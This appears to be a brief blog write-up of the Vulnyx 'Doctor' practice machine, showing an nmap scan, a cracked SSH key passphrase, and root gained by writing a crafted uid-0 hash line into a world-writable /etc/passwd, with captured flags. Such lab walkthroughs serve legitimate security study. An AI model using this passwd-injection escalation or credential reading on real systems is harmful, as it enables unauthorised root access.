---
date: 2024-10-29T22:26:28+08:00
title : 'Vulnyx-Doctor'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
$ nmap --script=vuln -sT -p 22,80 192.168.31.125 -o nmap_vuln.txt
Starting Nmap 7.94SVN ( https://nmap.org ) at 2024-10-29 10:04 EDT
Nmap scan report for doctor (192.168.31.125)
Host is up (0.00086s latency).

PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
| http-csrf:
| Spidering limited to: maxdepth=3; maxpagecount=20; withinhost=doctor
|   Found the following possible CSRF vulnerabilities:
|
|     Path: http://doctor:80/
|     Form id: test-form
|     Form action: #
|
|     Path: http://doctor:80/about.html
|     Form id: test-form
|     Form action: #
|
|     Path: http://doctor:80/doctor-item.php?include=Doctors.html
|     Form id: test-form
|_    Form action: #
| http-enum:
|   /css/: Potentially interesting directory w/ listing on 'apache/2.4.38 (debian)'
|   /img/: Potentially interesting directory w/ listing on 'apache/2.4.38 (debian)'
|_  /js/: Potentially interesting directory w/ listing on 'apache/2.4.38 (debian)'
|_http-stored-xss: Couldn't find any stored XSS vulnerabilities.
|_http-dombased-xss: Couldn't find any DOM based XSS.
MAC Address: 08:00:27:06:73:A8 (Oracle VirtualBox virtual NIC)

Nmap done: 1 IP address (1 host up) scanned in 30.95 seconds

admin@MiWiFi-RD04-srv:/home/admin$ cat user.txt
0819e6dfb35db7c61353e4dce311b397

$ cat password_of_id_rsa
unicorn          (id_rsa)

admin@MiWiFi-RD04-srv:/var/www/html$ ls -la /etc/passwd
-rw----rw- 1 root root 1395 abr 21  2023 /etc/passwd
admin@MiWiFi-RD04-srv:/var/www/html$ cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
bin:x:2:2:bin:/bin:/usr/sbin/nologin
sys:x:3:3:sys:/dev:/usr/sbin/nologin
sync:x:4:65534:sync:/bin:/bin/sync
games:x:5:60:games:/usr/games:/usr/sbin/nologin
man:x:6:12:man:/var/cache/man:/usr/sbin/nologin
lp:x:7:7:lp:/var/spool/lpd:/usr/sbin/nologin
mail:x:8:8:mail:/var/mail:/usr/sbin/nologin
news:x:9:9:news:/var/spool/news:/usr/sbin/nologin
uucp:x:10:10:uucp:/var/spool/uucp:/usr/sbin/nologin
proxy:x:13:13:proxy:/bin:/usr/sbin/nologin
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
backup:x:34:34:backup:/var/backups:/usr/sbin/nologin
list:x:38:38:Mailing List Manager:/var/list:/usr/sbin/nologin
irc:x:39:39:ircd:/var/run/ircd:/usr/sbin/nologin
gnats:x:41:41:Gnats Bug-Reporting System (admin):/var/lib/gnats:/usr/sbin/nologin
nobody:x:65534:65534:nobody:/nonexistent:/usr/sbin/nologin
_apt:x:100:65534::/nonexistent:/usr/sbin/nologin
systemd-timesync:x:101:102:systemd Time Synchronization,,,:/run/systemd:/usr/sbin/nologin
systemd-network:x:102:103:systemd Network Management,,,:/run/systemd:/usr/sbin/nologin
systemd-resolve:x:103:104:systemd Resolver,,,:/run/systemd:/usr/sbin/nologin
messagebus:x:104:110::/nonexistent:/usr/sbin/nologin
sshd:x:105:65534::/run/sshd:/usr/sbin/nologin
systemd-coredump:x:999:999:systemd Core Dumper:/:/usr/sbin/nologin
admin:x:1000:1000:admin,,,:/home/admin:/bin/bash

$ openssl passwd
Password:
Verifying - Password:
$1$gTOyIDIZ$48a9K2/60WkSV4Bnwn7xT1

$ root:$1$gTOyIDIZ$48a9K2/60WkSV4Bnwn7xT1:0:0:root:/root:/bin/bash
```

写入/etc/passwd

```text
admin@MiWiFi-RD04-srv:/home/admin$ cat user.txt
0819e6dfb35db7c61353e4dce311b397

root@MiWiFi-RD04-srv:~# ls
root.txt
root@MiWiFi-RD04-srv:~# id
uid=0(root) gid=0(root) grupos=0(root)
root@MiWiFi-RD04-srv:~# cat root.txt
dfde8cc67ed8819b2386dc74e472ecc6
```
